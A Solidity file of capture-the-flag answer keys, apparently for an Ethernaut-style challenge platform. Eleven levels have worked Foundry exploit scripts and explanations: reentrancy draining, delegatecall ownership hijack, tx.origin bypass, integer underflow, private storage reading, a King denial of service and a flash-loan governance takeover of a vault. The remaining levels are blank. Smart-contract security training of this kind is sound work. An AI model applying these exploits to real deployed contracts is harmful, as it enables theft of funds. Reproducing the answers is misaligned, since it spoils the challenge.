// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/*
 * SCH CTF Arena - Exploit Solutions
 * These snippets follow the platform-provided Exploit.s.sol format.
 */

// ==================================================
// 1. FALLBACK
// ==================================================

/*
Exploit logic:
1. Contribute 1 wei to satisfy the contribution requirement.
2. Send ETH directly to trigger receive() and become owner.
3. Call withdraw() to withdraw the contract's ETH.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    fallbackInstance.contribute{value: 1 wei}();

    (bool success,) = address(fallbackInstance).call{value: 1 wei}("");
    require(success, "ETH transfer failed");

    fallbackInstance.withdraw();

    vm.stopBroadcast();
}
*/

// ==================================================
// 2. FALLOUT
// ==================================================

/*
Exploit logic:
The intended constructor is misspelled as Fal1out instead of Fallout.
Consequently, it becomes a public function that anyone can call to overwrite
the owner address. Calling it from PLAYER_ADDRESS makes the caller the owner.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    falloutInstance.Fal1out{value: 1 wei}();
    
    vm.stopBroadcast();
}
*/

// ==================================================
// 3. COIN FLIP
// ==================================================

/*
Exploit logic:
The contract uses the previous block hash to determine the coin-flip outcome.
Since block hashes are publicly accessible, we can reproduce the same calculation
and submit the correct guess.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
    uint256 blockValue = uint256(blockhash(block.number - 1));
    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;
    coinflipInstance.flip(side);

    vm.stopBroadcast();
}
*/

// ==================================================
// 4. TELEPHONE
// ==================================================

/*
Exploit logic:
The contract checks tx.origin != msg.sender before changing ownership.
We deploy a helper contract and call changeOwner() through it.
tx.origin remains PLAYER_ADDRESS, while msg.sender becomes HelperContract.
This satisfies the condition and allows us to set PLAYER_ADDRESS as owner.

Platform exploit snippet:

contract HelperContract {
   
    Telephone telephoneInstance;
    
    constructor(Telephone  _telephoneInstance){
        telephoneInstance = Telephone(_telephoneInstance);
    }
    
    function changeOwner(address user) external {
        telephoneInstance.changeOwner(user);
    }
    
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(telephoneInstance);
    helper.changeOwner(PLAYER_ADDRESS);

    vm.stopBroadcast();
}
*/

// ==================================================
// 5. TOKEN
// ==================================================

/*
Exploit logic:
The contract uses Solidity 0.6.0, which does not automatically check
arithmetic underflow. Transferring one more token than our balance causes
the subtraction to wrap around to a very large uint256 value.
The require condition therefore passes, allowing our balance to underflow
and become extremely large.

Platform exploit snippet:

function run() external {

    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    uint256 balance = tokenInstance.balanceOf(PLAYER_ADDRESS);
    tokenInstance.transfer(address(0), balance + 1);

    vm.stopBroadcast();
}
*/

// ==================================================
// 6. DELEGATION
// ==================================================

/*
Exploit logic:
The Delegation contract forwards unknown function calls to Delegate using
delegatecall. We call pwn() through Delegation, triggering its fallback.
Since delegatecall executes using the caller's storage context, the owner
variable in Delegation is updated to PLAYER_ADDRESS.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    address(delegationInstance).call(abi.encodeWithSignature("pwn()"));

    vm.stopBroadcast();
}
*/

// ==================================================
// 7. FORCE
// ==================================================

/*
Exploit logic:
The Force contract has no payable functions or receive/fallback function.
We deploy a helper contract with ETH and use selfdestruct() to forcefully
transfer its balance to the Force contract.
This increases the Force contract's ETH balance without requiring it
to execute any function.

Platform exploit snippet:

contract HelperContract {
    constructor() payable {}

    function sendETH(address payable recipient) public {
        selfdestruct(recipient);
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract{value: 1 ether}();

    helper.sendETH(payable(address(forceInstance)));

    vm.stopBroadcast();
}
*/

// ==================================================
// 8. VAULT
// ==================================================

/*
Exploit logic:
The password is declared private, but private variables are still stored
on-chain and can be read directly from storage. Since locked occupies slot 0,
the password is stored in slot 1. We use vm.load() to retrieve the password
and pass it to unlock(), setting locked to false.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    bytes32 password = vm.load(address(vaultInstance), bytes32(uint256(1)));
    vaultInstance.unlock(password);

    vm.stopBroadcast();
}
*/

// ==================================================
// 9. KING
// ==================================================

/*
Exploit logic:
We deploy a helper contract and make it the new king by sending ETH equal
to the current prize. The helper's receive() function is designed to always revert.
When another user attempts to become king, the King contract uses transfer()
to pay the previous king. Since the helper rejects ETH, the transfer fails
and the entire transaction reverts, preventing further king changes.

Platform exploit snippet:

contract HelperContract {

    address public target;

    constructor(address _target) {
        target = _target;
    }

    function becomeKing() external payable {
        payable(target).call{value: msg.value}("");
    }

    receive() external payable {
        revert();
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(address(kingInstance));
    uint256 amount = kingInstance.prize();
    helper.becomeKing{value: amount}();

    vm.stopBroadcast();
}
*/

// ==================================================
// 10. RE-ENTRANCY
// ==================================================

/*
Exploit logic:
The contract updates the user's balance after sending ETH, allowing
repeated withdrawals before the balance is reduced. We deploy a helper
contract and donate ETH on its behalf. Its receive() function calls
withdraw() again whenever the target has enough ETH. This re-enters the
withdraw() function repeatedly and drains the contract's balance.

Platform exploit snippet:

contract HelperContract {

    Reentrance public target;
    uint256 public amount;
    
    constructor(Reentrance _target) public {
        target = _target;
    }
    
    function donate() external payable{
        amount = msg.value;
        target.donate{value: msg.value}(address(this));
    }
    
    function withdraw() external{
        target.withdraw(amount);
    }
    
    receive() external payable{
        if (address(target).balance >= amount) {
            target.withdraw(amount);
        }
    } 
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(reentranceInstance);
    helper.donate{value: 0.001 ether}();
    helper.withdraw();

    vm.stopBroadcast();
}
*/

// ==================================================
// 11. HOSTILE TAKEOVER
// ==================================================

/*
Exploit logic:
We use CivicCustody.checkout() to temporarily borrow all tokens held by
the custody contract. During its callback, our helper creates a governance
proposal. The snapshot records our temporarily increased token balance
as voting power, allowing us to satisfy the quorum requirement and
execute the proposal immediately. We request the entire ETH balance
of CivicVault and then return the borrowed tokens to CivicCustody.

Platform exploit snippet:

contract TakeoverHelper {

    CivicCouncil public civicCouncil;
    CivicCustody public custody;
    CivicToken public token;
    CivicVault public vault;
    uint256 public amount;
    address public player;
    
    constructor(CivicCouncil _civicCouncil, address _player) public{
        civicCouncil = _civicCouncil;
        token = CivicToken(civicCouncil.token());
        custody = CivicCustody(civicCouncil.custody());
        vault = CivicVault (civicCouncil.vault());
        player = _player;
    }
    
    function attack() external{
        amount = token.balanceOf(address(custody));
        custody.checkout(amount);
    }
    
    function receiveCustody(uint256 amount) external{
        uint256 vaultETH = address(vault).balance;
        uint256 proposalId = civicCouncil.propose(payable(player), vaultETH);
        civicCouncil.execute(proposalId); 
        token.transfer(address(custody), amount);       
    } 
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    TakeoverHelper helper = new TakeoverHelper(civicCouncilInstance, PLAYER_ADDRESS);
    helper.attack();

    vm.stopBroadcast();
}
*/

// ==================================================
// 12. ELEVATOR
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 13. PRIVACY
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 14. GATEKEEPER ONE
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 15. GATEKEEPER TWO
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 16. NAUGHT COIN
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 17. PRESERVATION
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 18. RECOVERY
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 19. MAGIC NUMBER
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 20. ALIEN CODEX
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 21. DENIAL
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 22. SHOP
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 23. DEX
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 24. DEX TWO
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 25. PUZZLE WALLET
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 26. MOTORBIKE
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/

// ==================================================
// 27. DOUBLE ENTRY POINT
// ==================================================

/*
Exploit logic:


Platform exploit snippet:


*/